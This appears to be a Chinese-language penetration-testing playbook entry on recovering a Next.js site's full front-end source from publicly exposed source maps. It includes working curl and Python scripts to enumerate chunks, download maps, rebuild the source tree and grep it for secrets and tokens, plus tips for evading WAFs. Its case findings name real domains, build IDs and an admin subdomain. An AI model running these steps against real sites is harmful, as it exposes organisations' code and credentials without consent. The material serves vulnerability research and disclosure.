# Next.js source map 未下线 → 前端原始源码无损还原（生产 / 开发构建通用）

## 适用面
任何 Next.js（App Router / Pages Router 皆可）站点，只要构建时
`productionBrowserSourceMaps` 未关闭（或 CDN/nginx 未拦 `/_next/static/**/*.map`），
匿名人就能下载到 webpack source map；带 `sourcesContent` 的 map 等于完整前端源码仓库。
**开发/预发构建（dev）危害更大**：代码与生产同源，且往往与生产共用后端与密钥。

## 前置
- HTTPS 可达目标；零 Cookie / 零 Token / 零账号。
- 本机若有 TUN / fake-IP / 全局代理：`curl --noproxy '*'`、`requests trust_env=False`。
- chunk hash 是构建指纹，必须现取。

## 复现步骤（照抄可用）

### 1) 确认是 Next.js 并取真实 chunk 列表
```bash
HOST=embed.example.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" "https://$HOST/" -o page.html

grep -oE '/_next/static/chunks/[A-Za-z0-9._-]+\.js' page.html | sort -u > chunks.txt
# 补齐框架/运行时 chunk（通常在页面里以 preload 链接出现，或从前一个 chunk 的 import() 里提取）
for p in main-app webpack framework polyfills; do
  grep -oE "/_next/static/chunks/${p}-[a-f0-9]+\.js" page.html | sort -u >> chunks.txt
done
sort -u chunks.txt -o chunks.txt
```

### 1b) 【推荐，dev 构建尤其有效】buildId + _buildManifest.js 一次拿全量 chunk 名单
```bash
# dev 构建通常直接在 __NEXT_DATA__ 暴露 buildId 与 runtimeConfig
BUILD_ID=$(grep -oE '"buildId":"[^"]+"' page.html | head -1 | cut -d'"' -f4)
grep -oE '"environment":"[^"]+"' page.html        # 例：development

# 构建清单匿名可读，列出全部 pages 与 static/chunks
curl -sk --noproxy '*' -A "$UA" \
  "https://$HOST/_next/static/$BUILD_ID/_buildManifest.js" -o bm.js
grep -oE 'static/chunks/[A-Za-z0-9._-]+\.js' bm.js | sort -u | sed 's#^#/_next/#' > chunks_all.txt
```
判据：200 + `application/javascript`，内容形如
`self.__BUILD_MANIFEST = { sortedPages: [...], "/route": ["static/chunks/pages/xxx.js", ...] }`。
**清单比解析首页 HTML 完整得多**：本例 lobby 首页只暴露少量 chunk，buildManifest 给出 179 个。
同目录下的 `_ssgManifest.js` / `_middlewareManifest.js` 也值得一并试。

### 2) 批量探测 .map
```bash
while read -r u; do
  printf '%-70s ' "$u"
  curl -sk --noproxy '*' -A "$UA" -o /dev/null \
    -w '%{http_code} %{size_download} %{content_type}\n' "https://$HOST${u}.map"
done < chunks.txt
```
判据：`200 <bytes> application/json` → map 在线。
`404 9 text/plain`（body 为 `Not Found`）→ 已关闭。

### 3) 校验 sourcesContent
```python
import json, urllib.request
url = "https://%s/_next/static/chunks/<chunk>.js.map" % HOST
req = urllib.request.Request(url, headers={"User-Agent": UA})
d = json.load(urllib.request.urlopen(req))
src, cont = d.get("sources") or [], d.get("sourcesContent") or []
print("sources=%d sourcesContent=%d" % (len(src), len(cont)))
print(src[:5])
```

### 4) 还原源码树
```python
import json, os
d = json.load(open("chunk.map", encoding="utf-8"))
for s, c in zip(d["sources"], d["sourcesContent"] or []):
    if c is None: continue
    p = s
    for pre in ("webpack://_N_E/./", "webpack:///./", "webpack://_N_E/", "webpack:///"):
        if p.startswith(pre): p = p[len(pre):]
    p = os.path.normpath(os.path.join("src_recovered", p.lstrip("/")))
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, "w", encoding="utf-8").write(c)
```
随后重点 grep：`process.env`、`x-api-key`、`partnerId`、`graphql`、`socket`、
`document.cookie`、`localStorage`、`Authorization`、内部域名/内网服务名。

### 5) 阴性对照（必做）
```bash
# 5a) 不存在路径，验证 200 不是统一兜底
curl -sk --noproxy '*' -o - -w '\n%{http_code} %{size_download} %{content_type}\n' \
  "https://$HOST/zzz-none-$(date +%s)"
# 期望 404（本例 dev 站为 404 页 5064B）

# 5b) 同品牌其它主域的同一 chunk
curl -sk --noproxy '*' -o - -w '\n%{http_code} %{size_download} %{content_type}\n' \
  "https://<同品牌主域>/_next/static/chunks/<hash>.js.map"
```
主域 404 / 目标子域 200 → 单应用构建配置遗漏；全站 200 → 全局配置问题。

## 实际案例结论（本条目来源）

### 案例 A（finding 1239，生产）
- 目标 `embed-webapp.www.getsetup.io`：18 个 chunk 中 17 个 map 可下，最大 2.6MB。
- 单份 map：sources=286 / sourcesContent=285；另一份 495/494，还原 111+ 个
  `src/**/*.ts(x)`，含页面组件、GraphQL 文档、socket.io 的 `auth / embedNoAuth` 协议、
  `isAdmin` 状态与 partnerId 配置。
- map 内**没有**服务端密钥 → 定级 low（只算实现细节与接口契约泄露）。
- 同域主站 map 全部 404，说明不是框架默认行为。

### 案例 B（finding 1330，dev 环境，本条新增）
- 目标 `*.gsudevelopment.com`（getsetup 的开发环境副本，同一套业务代码）：
  - `https://lobby.www.gsudevelopment.com/` 的 `__NEXT_DATA__` 给出
    `buildId=vTON0Kb3VBUk8-8CEK7Z9`、`runtimeConfig.environment=development`。
  - `/_next/static/vTON0Kb3VBUk8-8CEK7Z9/_buildManifest.js` → 200 / 8450B，列出全部 pages 与 chunk。
  - `/_next/static/chunks/pages/_app-e14edd173d4e4dcb.js.map` → 200 / 5,812,345B，
    `sources=427` 且 `sourcesContent` 为完整源码（命中 `hooks/useExternalToken.ts`、
    GraphQL 客户端与内部服务调用逻辑）。
  - `https://www.gsudevelopment.com/_next/static/chunks/*.js.map`：25 个 chunk 的 map 全部 200
    （例 `a6dad97d9634a72d.js.map` = 115,717B）。
  - `https://nimda.www.gsudevelopment.com/_next/static/s9JDUnG67Or8AjjsTIhmW/_buildManifest.js`
    → 200 / 8450B，179 个 chunk 均可按同法探测。
- 阴性对照：同主机 `/zzz-none-50594` → 404 页 5064B，证明 .map 的 200 不是统一兜底响应。
- **同一 dev 栈的后端图纸**：dev GraphQL 端点开放 introspection，可得 77 个 Query / 34 个 Mutation
  （该部分为任务记录中的旁证，本条未附独立请求证据）。source map 提供前端调用点，
  introspection 提供后端字段，两者拼起来就是定向攻击的完整图纸。
- 定级：source map 本身 low；但 dev 副本与生产共用后端/密钥时，完整前端实现 + schema
  可支撑定向接口攻击 → 合并条目按 **medium** 记。

## 误报 / 失败排查
| 现象 | 原因 | 处置 |
|---|---|---|
| 404 + 9B "Not Found" | productionBrowserSourceMaps=false | 换其它子域/其它 Next 应用 |
| 200 + text/html | SPA fallback 返回了首页 | 必须校验 content-type 为 json |
| sources 有、sourcesContent 空 | 构建 strip 内容 | 只能拿目录/文件名 |
| /_next/*.map 403/被拦 | WAF/CDN 规则 | 换 UA 或 --resolve 直连源站 |
| JSON 解析失败 | 传输被压缩/截断 | --compressed 或流式落盘 |
| buildManifest 404 | 生产 App Router 构建可能无此文件 | 退回解析 HTML + chunk 内 import() 扩散 |
| 任意路径都 200 | 服务器统一兜底 | 必须做 404 阴性对照，否则不能定罪 |

## 定级口径
- 仅泄露接口契约/前端逻辑 → low / medium。
- dev/预发构建、且与生产共用后端/密钥 → medium 起。
- map 中出现硬编码密钥、内部服务 token、后台地址且可直接利用 → 升级 high。